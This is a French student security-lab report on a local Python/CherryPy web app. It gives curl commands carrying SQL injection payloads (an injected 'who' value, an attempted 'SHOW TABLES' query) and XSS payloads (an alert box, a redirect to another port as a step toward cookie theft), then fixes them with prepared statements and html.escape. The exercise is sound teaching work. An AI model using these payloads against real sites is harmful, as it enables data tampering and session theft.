# Rendu "Injection"

## Binome

Wu, Stéphane, email: stephane.wu.etu@univ-lille.fr
Barreaux , Jules, email: jules.barreaux.etu@univ-lille.fr


## Question 1

* Quel est ce mécanisme? 

Une fonction JavaScript sera lancée lorsque l'on enverra le formulaire, et donc avant d'atteindre le backend du serveur Python. Cette fonction veillera à contrôler les mots saisis par l'utilisateur, en s'assurant qu'ils ne contiennent que des lettres et des chiffres, afin de prévenir les injections SQL.

* Est-il efficace? Pourquoi? 

Tout d'abord, ce mécanisme n'est efficace que dans le cas où l'on souhaite que l'utilisateur entre uniquement des valeurs composées de lettres ou de chiffres. Cependant, si l'on souhaite autoriser l'utilisation de caractères spéciaux, ce mécanisme devient limitant.

De plus, il est possible de modifier la page source en supprimant l'événement onsubmit qui permet la validation. En effet, le script JavaScript s'exécute du côté du client et peut donc être modifié.

En résumé, ce n'est pas une méthode efficace.

## Question 2

* Votre commande curl:

curl 'http://localhost:8080/' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: fr-FR,fr;q=0.9,en-US;q=0.8,en;q=0.7' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Cookie: ExempleCookie="Valeur du cookie"' \
  -H 'Origin: http://localhost:8080' \
  -H 'Referer: http://localhost:8080/' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Chrome OS"' \
  --data-raw 'chaine=ê,"#&submit=OK' \
  --compressed

## Question 3

* Votre commande curl qui va permettre de rajouter une entree en mettant un contenu arbutraire dans le champ 'who'
choisissezUnMotDePassecurl localhost:8080 --data-raw "chaine=l','Jules and  steph') -- & submit=OK"
* Expliquez comment obtenir des informations sur une autre table
Nous avons essayé de faire ceci : curl 'http://localhost:8080/' --data-raw 'chaine=1; SHOW TABLES; --&submit=OK'
C'est une commande qui nous aurait permis d'utiliser des commandes SQL à travers le formulaire. Cependant, cela n'est apparemment plus possible.


## Question 4

Rendre un fichier server_correct.py avec la correction de la faille de
sécurité. Expliquez comment vous avez corrigé la faille.

Afin de corriger la faille, nous avons veillé à ce que les paramètres de la requête SQL soient préparés à l'avance. À l'aide de cette requête préparée, on élimine le risque d'injection SQL.

Nous avons procédé de la manière suivante :

if cherrypy.request.method == "POST":
       requete = "INSERT INTO chaines (txt,who) VALUES(%s,%s)"
        ip=(post["chaine"],cherrypy.request.remote.ip)
        print("req: [" + requete + "]")
        cursor.execute(requete,ip)
        self.conn.commit()

## Question 5

* Commande curl pour afficher une fenetre de dialog. 

curl 'http://localhost:8080/' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: fr-FR,fr;q=0.9,en-US;q=0.8,en;q=0.7' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Cookie: ExempleCookie="Valeur du cookie"' \
  -H 'Origin: http://localhost:8080' \
  -H 'Referer: http://localhost:8080/' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Chrome OS"' \
  --data-raw 'chaine=<script\> alert("Fenetre de dialogue")<\/script>&submit=OK'' \
  --compressed

Commande curl pour lire les cookies

Tout d'abord, cette commande va permettre de rediriger l'utilisateur vers un autre url :
curl 'http://localhost:8080/' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: fr-FR,fr;q=0.9,en-US;q=0.8,en;q=0.7' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Cookie: ExempleCookie="Valeur du cookie"' \
  -H 'Origin: http://localhost:8080' \
  -H 'Referer: http://localhost:8080/' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"' \
  -H 'sec-ch-ua-mobile: ?0' \
  
  -H 'sec-ch-ua-platform: "Chrome OS"' \
  --data-raw 'chaine=<script\>document.location="http://localhost:8082"<\/script> 
  &submit=OK' \
  --compressed

On peut ensuite effectuer la commande permettant de récupérer les cookies pour tester.

## Question 6

Rendre un fichier server_xss.py avec la correction de la
faille. Expliquez la demarche que vous avez suivi.

On cherche à empêcher l'utilisation et l'exécution de scripts qui pourraient être malveillants, notamment ce que nous avons fait avec curl dans la question précédente.

Pour ce faire, nous avons ajouté entre les deux balises <li\> l'utilisation de html.escape autour de "s". Nous avons également importé "import html" qui est la bibliothèque de python pour le html. Après avoir testé, nous avons constaté que les commandes curl testées précédemment ne fonctionnaient plus, car les balises HTML sont maintenant interprétées comme du texte et non comme des balises JavaScript/HTML. Et donc, les commandes cURL que nous avions utilisées précédemment sont maintenant affichées directement sur la page web.


